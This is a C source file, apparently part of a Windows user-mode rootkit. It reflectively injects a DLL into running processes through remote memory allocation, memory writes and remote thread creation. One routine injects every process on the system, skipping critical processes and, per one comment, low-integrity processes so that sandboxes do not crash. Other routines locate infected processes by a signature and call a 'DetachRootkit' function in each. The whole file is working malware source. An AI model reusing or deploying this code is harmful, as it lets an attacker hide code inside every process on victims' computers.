#include "ctprocess.h"
#include "ctdef.h"
#include "ctwin.h"
#include "ReflectiveDllMain.h"
#include <Shlwapi.h>
#include <Psapi.h>

BOOL InjectDllReflective(DWORD processId, LPBYTE dll, DWORD dllSize, DWORD timeout)
{
	BOOL result = FALSE;

	// The bitness of the process must match the bitness of the DLL, otherwise the process will crash.
	BOOL isProcess64Bit, isDll64Bit;
	if (Is64BitProcess(processId, &isProcess64Bit) && IsExecutable64Bit(dll, &isDll64Bit) && isProcess64Bit == isDll64Bit)
	{
		HANDLE process = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, processId);
		if (process)
		{
			// Check, if the executable name is on the exclusion list (see: PROCESS_EXCLUSIONS)
			BOOL processExcluded = FALSE;
			WCHAR processName[MAX_PATH + 1];
			if (GetProcessFileName(processId, processName, MAX_PATH))
			{
				LPCWSTR exclusions[] = PROCESS_EXCLUSIONS;
				for (ULONG i = 0; i < sizeof(exclusions) / sizeof(LPCWSTR); i++)
				{
					if (!StrCmpIW(processName, exclusions[i]))
					{
						processExcluded = TRUE;
						break;
					}
				}
			}

			if (!processExcluded)
			{
				// Do not inject critical processes (smss, csrss, wininit, etc.).
				ULONG breakOnTermination;
				if (NT_SUCCESS(NtQueryInformationProcess(process, ProcessBreakOnTermination, &breakOnTermination, sizeof(ULONG), NULL)) && !breakOnTermination)
				{
					// Sandboxes tend to crash when injecting shellcode. Only inject medium IL and above.
					DWORD integrityLevel;
					if (GetProcessIntegrityLevel(process, &integrityLevel) && integrityLevel >= SECURITY_MANDATORY_MEDIUM_RID)
					{
						// Get function pointer to the shellcode that loads the DLL reflectively.
						DWORD entryPoint = GetExecutableFunction(dll, "ReflectiveDllMain");
						if (entryPoint)
						{
							// The parameter block is written right after the DLL bytes, so the shellcode can
							// select which hook groups to install. The block is 16-byte aligned.
							SIZE_T parametersOffset = ((SIZE_T)dllSize + 15) & ~(SIZE_T)15;
							LPBYTE allocatedMemory = (LPBYTE)VirtualAllocEx(process, NULL, parametersOffset + sizeof(CT_LOAD_PARAMS), MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
							if (allocatedMemory)
							{
								CT_LOAD_PARAMS parameters;
								parameters.Magic = CT_LOAD_PARAMS_MAGIC;
								parameters.DllBase = allocatedMemory;
								parameters.FeatureMask = CT_FEATURE_ALL;
								parameters.Reserved = 0;

								if (WriteProcessMemory(process, allocatedMemory, dll, dllSize, NULL) &&
									WriteProcessMemory(process, allocatedMemory + parametersOffset, &parameters, sizeof(parameters), NULL))
								{
									HANDLE thread = NULL;
									if (NT_SUCCESS(CT_NtCreateThreadEx(&thread, 0x1fffff, NULL, process, allocatedMemory + entryPoint, allocatedMemory + parametersOffset, 0, 0, 0, 0, NULL)))
									{
										if (timeout > 0 && WaitForSingleObject(thread, timeout) == WAIT_OBJECT_0)
										{
											// Return TRUE, only if DllMain returned TRUE.
											// DllMain returns FALSE, for example, if ct is already injected.
											DWORD exitCode;
											if (GetExitCodeThread(thread, &exitCode))
											{
												result = exitCode != 0;
											}
										}

										CloseHandle(thread);
									}
								}
							}
						}
					}
				}
			}

			CloseHandle(process);
		}
	}

	return result;
}
BOOL InjectAllProcesses(LPBYTE dll32, DWORD dll32Size, LPBYTE dll64, DWORD dll64Size)
{
	BOOL result = FALSE;

	LPDWORD processes = NEW_ARRAY(DWORD, 10000);
	DWORD processCount = 0;
	if (EnumProcesses(processes, sizeof(DWORD) * 10000, &processCount))
	{
		processCount /= sizeof(DWORD);

		for (DWORD i = 0; i < processCount; i++)
		{
			InjectDllReflective(processes[i], dll32, dll32Size, 0);
			InjectDllReflective(processes[i], dll64, dll64Size, 0);
		}

		result = TRUE;
	}

	FREE(processes);
	return result;
}

BOOL GetCTProcesses(PCT_PROCESS ctProcesses, LPDWORD count)
{
	BOOL result = TRUE;
	DWORD actualCount = 0;

	LPDWORD processes = NEW_ARRAY(DWORD, 10000);
	DWORD processCount = 0;
	HMODULE *modules = NEW_ARRAY(HMODULE, 10000);
	DWORD moduleCount = 0;
	BYTE moduleBytes[10];

	if (EnumProcesses(processes, 10000 * sizeof(DWORD), &processCount))
	{
		processCount /= sizeof(DWORD);

		for (DWORD i = 0; i < processCount; i++)
		{
			HANDLE process = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processes[i]);
			if (process)
			{
				if (EnumProcessModulesEx(process, modules, 10000 * sizeof(HMODULE), &moduleCount, LIST_MODULES_ALL))
				{
					moduleCount /= sizeof(HMODULE);

					for (DWORD j = 0; j < moduleCount; j++)
					{
						if (ReadProcessMemory(process, &((LPBYTE)modules[j])[CT_HEADER_OFFSET], moduleBytes, 10, NULL))
						{
							WORD signature = *(LPWORD)moduleBytes;
							if (signature == CT_SIGNATURE || signature == CT_SERVICE_SIGNATURE || signature == CT_HELPER_SIGNATURE)
							{
								if (actualCount < *count)
								{
									ctProcesses[actualCount].ProcessId = processes[i];
									ctProcesses[actualCount].Signature = signature;
									ctProcesses[actualCount++].DetachAddress = signature == CT_SIGNATURE || signature == CT_SERVICE_SIGNATURE ? *(DWORD64*)&moduleBytes[2] : 0;
								}
								else
								{
									result = FALSE;
								}

								break;
							}
						}
					}
				}

				CloseHandle(process);
			}
		}
	}

	FREE(processes);
	FREE(modules);

	*count = actualCount;
	return result;
}
BOOL DetachInjectedProcess(PCT_PROCESS ctProcess)
{
	BOOL result = FALSE;

	if (ctProcess->Signature == CT_SIGNATURE)
	{
		HANDLE process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, ctProcess->ProcessId);
		if (process)
		{
			// CT_PROCESS.DetachAddress is a function pointer to DetachRootkit()
			HANDLE thread = NULL;
			if (NT_SUCCESS(CT_NtCreateThreadEx(&thread, 0x1fffff, NULL, process, (LPVOID)ctProcess->DetachAddress, NULL, 0, 0, 0, 0, NULL)))
			{
				result = TRUE;
				CloseHandle(thread);
			}

			CloseHandle(process);
		}
	}

	return result;
}
BOOL DetachInjectedProcessById(DWORD processId)
{
	BOOL result = FALSE;
	PCT_PROCESS ctProcesses = NEW_ARRAY(CT_PROCESS, 1000);
	DWORD ctProcessCount = 1000;

	if (GetCTProcesses(ctProcesses, &ctProcessCount))
	{
		for (DWORD i = 0; i < ctProcessCount; i++)
		{
			if (ctProcesses[i].Signature == CT_SIGNATURE && ctProcesses[i].ProcessId == processId)
			{
				result = DetachInjectedProcess(&ctProcesses[i]);
				break;
			}
		}
	}

	FREE(ctProcesses);
	return result;
}
VOID DetachAllInjectedProcesses()
{
	PCT_PROCESS ctProcesses = NEW_ARRAY(CT_PROCESS, 1000);
	DWORD ctProcessCount = 1000;

	if (GetCTProcesses(ctProcesses, &ctProcessCount))
	{
		for (DWORD i = 0; i < ctProcessCount; i++)
		{
			if (ctProcesses[i].Signature == CT_SIGNATURE)
			{
				DetachInjectedProcess(&ctProcesses[i]);
			}
		}
	}

	FREE(ctProcesses);
}
BOOL DetachCTService()
{
	BOOL result = FALSE;
	PCT_PROCESS ctProcesses = NEW_ARRAY(CT_PROCESS, 1000);
	DWORD ctProcessCount = 1000;

	if (GetCTProcesses(ctProcesses, &ctProcessCount))
	{
		for (DWORD i = 0; i < ctProcessCount; i++)
		{
			if (ctProcesses[i].Signature == CT_SERVICE_SIGNATURE)
			{
				HANDLE process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, ctProcesses[i].ProcessId);
				if (process)
				{
					// CT_PROCESS.DetachAddress is a function pointer to DetachService()
					HANDLE thread = NULL;
					if (NT_SUCCESS(CT_NtCreateThreadEx(&thread, 0x1fffff, NULL, process, (LPVOID)ctProcesses[i].DetachAddress, NULL, 0, 0, 0, 0, NULL)))
					{
						result = TRUE;
						CloseHandle(thread);
					}

					CloseHandle(process);
				}
			}
		}
	}

	FREE(ctProcesses);
	return result;
}